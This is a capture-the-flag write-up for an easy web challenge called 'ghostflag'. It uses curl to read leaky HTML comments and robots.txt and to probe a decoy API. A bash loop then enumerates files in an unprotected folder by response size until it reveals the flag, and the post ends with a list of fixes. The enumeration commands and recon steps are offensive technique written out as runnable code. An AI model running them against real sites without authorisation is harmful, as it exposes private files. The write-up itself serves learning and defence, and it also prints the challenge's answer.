---
title: "NCTF 2026: ghostflag (info disclosure + directory enumeration)"
description: "Talkative HTML comments and a public folder: security through obscurity does not hold."
date: 2026-11-30 11:40:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web (easy, 100 pts) |
| **Flag** | `NCTF{cf96ef418e8fc7356f5c3ccf}` |
| **Solved By** | **5KY11D01** |

---

![ghostflag: overview](/assets/img/posts/nctf/nctf-ghostflag-01-brief.svg){: .shadow .rounded-10 }


### ghostflag write-up

An "agency" site that leaks its own secrets through chatty HTML comments, then hides the flag in a public directory. The challenge is about telling real from fake and understanding that security by obscurity is not security.

> The instance URL below is per-player and ephemeral.
{: .prompt-info }

#### Reconnaissance

Read the full source, including HTML comments:

```bash
curl -s -i --http1.1 https://ie2icpopepl35ust.t.ctf.tg/
```

The comments hand us the path:

```html
<!-- The folder /secret_files/fnd_password/ contains the dormant agents' passwords.
     DO NOT EXPOSE THIS FOLDER PUBLICLY! -->
<!-- Backup pattern: backup_dd_mm_yyyy.sql -->
<!-- Server: Apache 2.4.57 | Flask 3.0.0 | Python 3.11 -->
```

`robots.txt` confirms the sensitive folders:

```
Disallow: /secret_files/
Disallow: /backup
Disallow: /admin
```

The JS front-end posts to `/api/agent/check` with `{"agent_id": "..."}`.

#### First trap: the fake-flag API

```bash
curl -s -X POST https://ie2icpopepl35ust.t.ctf.tg/api/agent/check \
  -H 'Content-Type: application/json' -d '{"agent_id":"GHOST-0001"}'
# {"message":"Access granted. NCTF{FAK3_F14G_TR0P_F4CILE_OUBIEN?}.","status":"authenticated"}
```

`FAK3_F14G_TR0P_F4CILE_OUBIEN?` is leet for "fake flag too easy right?" - a decoy. Any `GHOST-*` id returns the same string, so there is no real check behind it.

#### The catch-all behaviour

Any unknown URL returns the homepage (2806 bytes) with a 200 instead of a real 404:

```bash
curl -s https://ie2icpopepl35ust.t.ctf.tg/nonexistent -o /dev/null -w 'size=%{size_download}\n'
# size=2806
```

So enumeration cannot rely on the status code; we rely on the **response size**: anything that is not 2806 bytes is a real file. `/admin` and `/backup` return `403`, dead ends.

#### Exploitation: enumerate the secret folder

```bash
base=https://ie2icpopepl35ust.t.ctf.tg
dir=/secret_files/fnd_password
for n in flag.txt flag.json credentials.txt passwords.txt backup.txt \
         agents.txt config.py .htpasswd secret.txt message.txt; do
  curl -s --max-time 15 "$base$dir/$n" -o /tmp/b
  s=$(wc -c </tmp/b)
  if [ "$s" != "2806" ] && [ "$s" -gt 0 ]; then echo "=== $n ($s) ==="; cat /tmp/b; echo; fi
done
```

Output:

```
=== credentials.txt (94) ===   OLD CREDENTIALS - DEPRECATED ... (decoy)
=== backup.txt (165) ===       Hash: $2y$10$... Note: this hash is a decoy (decoy)
=== flag.json (134) ===
{
    "mission": "ECHO-7",
    "flag": "NCTF{cf96ef418e8fc7356f5c3ccf}",
    "agent": "ECHO-7-ALPHA",
    "clearance": "TOP_SECRET"
}
```

`flag.json` references Mission ECHO-7, matching the homepage card, which confirms it is the real one. **Flag:** `NCTF{cf96ef418e8fc7356f5c3ccf}`

#### The logic and the flaws

A very common real-world bad habit: putting sensitive data in publicly reachable places, trusting no one will find them. The flaws: (1) chatty HTML comments left in production that reveal the internal structure; (2) a sensitive folder exposed with no authentication; (3) no access control on its files; (4) a catch-all returning 200 everywhere, meant to hinder enumeration but protecting nothing; (5) decoys (fake API flag, fake hash) that slow without securing.

#### How to fix every flaw

- **Strip all sensitive comments** from HTML/JS before production (no internal paths, stacks, or backup formats).
- **Move secret files out of the web root.** A file like `flag.json` should never be server-reachable.
- **Protect server files with real authentication** (server-side checks, not a `GHOST-\d{4}` regex) and correct permissions (`deny all` on `/secret_files/` in nginx, not just a `Disallow` in `robots.txt`, which only advertises the folder).
- **Return real 404s** for missing resources; drop the decoys; never store credentials, even "deprecated" ones, in reachable files.


![ghostflag: exploit run](/assets/img/posts/nctf/nctf-ghostflag-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
